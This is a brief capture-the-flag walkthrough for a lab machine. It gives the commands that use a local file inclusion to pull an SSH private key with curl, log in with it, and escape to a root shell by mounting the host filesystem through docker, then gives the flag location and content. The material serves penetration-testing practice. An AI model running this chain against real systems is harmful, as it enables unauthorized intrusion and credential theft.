# Docker Escape CTF - Complete Walkthrough

## 📋 Machine Quick Reference

| Component | Details |
|-----------|---------|
| **Machine IP** | `http://192.168.20.6` |
| **Homepage** | `http://192.168.20.6/` (Black screen with "CURL EVERYTHING") |
| **Hidden Hint** | `<!-- /ctf/ might have answers - check access.log and config backups -->` |
| **LFI Vulnerability** | `http://192.168.20.6/ctf/page.php?file=` |
| **Key Files in /ctf/** | `http://192.168.20.6/ctf/access.log`<br>`http://192.168.20.6/ctf/config.php.bak`<br>`http://192.168.20.6/ctf/README.md`<br>`http://192.168.20.6/ctf/backup.zip`<br>`http://192.168.20.6/ctf/info.php` |
| **SSH Key Location** | `http://192.168.20.6/ctf/page.php?file=/opt/.secret_cache/.thumb_data` |
| **SSH Login** | `ssh -i nicrex_key nicrex@192.168.20.6` |
| **Docker Escape** | `docker run -it -v /:/hostos ubuntu:latest chroot /hostos /bin/bash` |
| **Flag Location** | `/root/.local/share/Trash/files/deleted` |
| **Flag Content** | `FLAG{you_again_bitch}` |

---

## 🔍 Quick Commands

```bash
# Get the SSH key via LFI
curl "http://192.168.20.6/ctf/page.php?file=/opt/.secret_cache/.thumb_data" > nicrex_key
chmod 600 nicrex_key

# SSH into the machine
ssh -i nicrex_key nicrex@192.168.20.6

# Docker escape to root
docker run -it -v /:/hostos ubuntu:latest chroot /hostos /bin/bash

# Find the flag
cat /root/.local/share/Trash/files/deleted
